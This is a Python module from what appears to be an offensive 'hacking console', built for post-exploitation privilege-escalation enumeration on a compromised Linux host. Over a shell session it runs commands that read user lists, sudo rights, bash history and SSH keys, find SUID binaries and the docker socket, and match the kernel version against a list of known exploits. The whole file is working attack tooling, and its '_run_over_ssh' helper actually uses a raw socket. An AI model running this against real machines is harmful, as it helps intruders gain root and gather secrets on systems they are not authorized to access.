# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/post_privesc_linux.py — REPLACE. Adds kernel CVE matching + deeper checks.
import json
import os
import re
import socket
import time
from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "post_privesc_linux",
    "category": "session",
    "description": "Linux privesc — SUID, sudo, kernel CVE match, capabilities, cron",
    "short_desc": "Linux privesc + kernel CVE",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "SESSION_ID": "",
    "TIMEOUT": "15",
    "KERNEL_MATCH": "yes",
}
REQUIRED = ["SESSION_ID"]

PRIVESC_CHECKS = [
    ("kernel", "uname -a; cat /proc/version 2>/dev/null | head -2"),
    ("users", "cat /etc/passwd | grep -v nologin | grep -v false"),
    ("sudo_perms", "sudo -l 2>&1 | head -20"),
    ("sudo_version", "sudo --version 2>/dev/null | head -2"),
    ("suid", "find / -perm -4000 -type f -not -path '/proc/*' -not -path '/sys/*' 2>/dev/null | head -30"),
    ("sgid", "find / -perm -2000 -type f -not -path '/proc/*' 2>/dev/null | head -20"),
    ("capabilities", "getcap -r / 2>/dev/null | head -20"),
    ("writable_etc", "find /etc -writable -type f 2>/dev/null | head -20"),
    ("cron", "cat /etc/crontab 2>/dev/null; ls -la /etc/cron.d/ 2>/dev/null"),
    ("docker", "docker ps 2>/dev/null; ls -la /var/run/docker.sock 2>/dev/null"),
    ("groups", "id"),
    ("env", "env | grep -i -E 'path|shell|home'"),
    ("history", "cat ~/.bash_history 2>/dev/null | tail -20"),
    ("ssh_keys", "ls -la ~/.ssh/ 2>/dev/null; cat ~/.ssh/*.pub 2>/dev/null"),
    ("nfs", "cat /etc/exports 2>/dev/null; mount | grep -i nfs"),
    ("passwd_write", "ls -la /etc/passwd /etc/shadow 2>/dev/null"),
]


def _find_session(sid):
    base = "workspaces"
    if not os.path.isdir(base):
        return None
    for ws in os.listdir(base):
        p = f"{base}/{ws}/sessions/{sid}.json"
        if os.path.isfile(p):
            with open(p) as f:
                return json.load(f)
    return None


def _run_over_ssh(session, cmd, timeout):
    target = session["target"]
    host, port = target.rsplit(":", 1)
    port = int(port)
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(10)
    try:
        s.connect((host, port))
    except Exception as e:
        return None, str(e)
    try:
        s.sendall((cmd + "\n").encode())
        time.sleep(0.3)
        s.settimeout(timeout)
        data = b""
        start = time.time()
        while time.time() - start < timeout:
            try:
                chunk = s.recv(4096)
                if not chunk:
                    break
                data += chunk
                if len(data) > 50000:
                    break
                if data.endswith(b"$ ") or data.endswith(b"# "):
                    break
            except socket.timeout:
                break
        return data.decode("utf-8", "ignore"), None
    except Exception as e:
        return None, str(e)
    finally:
        try:
            s.close()
        except Exception:
            pass


def _analyze_output(name, output):
    signals = []
    if not output:
        return signals
    low = output.lower()
    if name == "sudo_perms":
        if "nopasswd" in low:
            signals.append("SUDO: passwordless sudo available")
        if "(all" in low or "all)" in low:
            signals.append("SUDO: full sudo access (ALL)")
        if "/bin/bash" in low or "bin/sh" in low:
            signals.append("SUDO: shell access via sudo")
    if name == "suid" and output.strip():
        dangerous = ["nmap", "vim", "nano", "find", "bash", "sh", "python",
                     "perl", "ruby", "vi", "less", "more", "cp", "mv"]
        for line in output.splitlines():
            for d in dangerous:
                if f"/{d}" in line:
                    signals.append(f"SUID: {line.strip()[:80]}")
    if name == "docker":
        if "docker.sock" in output or "CONTAINER ID" in output:
            signals.append("DOCKER: docker socket accessible — host escape")
    if name == "cron":
        if "root" in low and ("* * * * *" in low or "runs" in low):
            signals.append("CRON: root cron job visible")
    if name == "capabilities":
        if output.strip():
            signals.append(f"CAPABILITIES: {output.strip()[:120]}")
    if name == "writable_etc":
        if output.strip():
            signals.append(f"WRITABLE: /etc writable — {output.strip()[:100]}")
    if name == "nfs":
        if "no_root_squash" in low:
            signals.append("NFS: no_root_squash — mount-based privesc")
    return signals


def run(options, findings=None):
    sid = options["SESSION_ID"].strip()
    timeout = int(options.get("TIMEOUT", "15"))
    kernel_match = options.get("KERNEL_MATCH", "yes").lower() == "yes"

    module("LINUX PRIVESC ENUMERATION")
    info(f"Session: {sid}")

    session = _find_session(sid)
    if not session:
        err(f"session '{sid}' not found")
        return

    info(f"Target: {session['target']}")
    divider()

    all_results = {}
    all_signals = []
    kernel_version = None

    for name, cmd in PRIVESC_CHECKS:
        info(f"[{name}]")
        output, err_msg = _run_over_ssh(session, cmd, timeout)
        if err_msg:
            warn(f"  error: {err_msg}")
            continue
        if not output or not output.strip():
            info("  (empty)")
            continue
        all_results[name] = output
        lines = output.strip().splitlines()
        for line in lines[:3]:
            print(f"  {C.CYAN}{line[:100]}{C.RESET}")

        if name == "kernel":
            m = re.search(r"Linux\s+\S+\s+(\d+\.\d+\.\d+)", output)
            if m:
                kernel_version = m.group(1)
                info(f"  kernel version: {kernel_version}")

        signals = _analyze_output(name, output)
        for sig in signals:
            found(f"  {sig}")
            all_signals.append(sig)

    # Kernel CVE match
    if kernel_match and kernel_version:
        divider()
        info(f"matching kernel {kernel_version} to known exploits...")
        try:
            from modules.exploit_kernel_match import KERNEL_EXPLOITS, _parse_kernel, _matches
            kv = _parse_kernel(kernel_version)
            for exp in KERNEL_EXPLOITS:
                if _matches(kv, exp["affected"]):
                    found(f"  KERNEL CVE: {exp['cve']} — {exp['name']}")
                    warn(f"    {exp['desc']}")
                    all_signals.append(f"KERNEL_CVE: {exp['cve']} — {exp['name']}")
                    if findings:
                        findings.add_vuln({
                            "type": "kernel_exploit_match",
                            "url": session["target"],
                            "detail": f"{exp['cve']} — {exp['name']}",
                        }, severity="CRITICAL")
        except Exception as e:
            warn(f"kernel match error: {e}")

    # Save output
    ws = findings.workspace if findings else "default"
    outdir = f"workspaces/{ws}/output"
    os.makedirs(outdir, exist_ok=True)
    out_path = f"{outdir}/privesc_{sid}_{int(time.time())}.txt"
    with open(out_path, "w") as f:
        for name, out in all_results.items():
            f.write(f"\n===== {name} =====\n{out}\n")

    divider()
    if all_signals:
        success(f"PRIVESC CANDIDATES FOUND: {len(all_signals)}")
        info(f"  full output: {out_path}")
        if findings:
            for sig in all_signals:
                findings.add_vuln({
                    "type": "privesc_candidate",
                    "url": session["target"],
                    "detail": sig,
                }, severity="HIGH")
    else:
        info("no obvious privesc candidates — manual review still advised")
        info(f"full output: {out_path}")
    success("privesc enumeration complete")
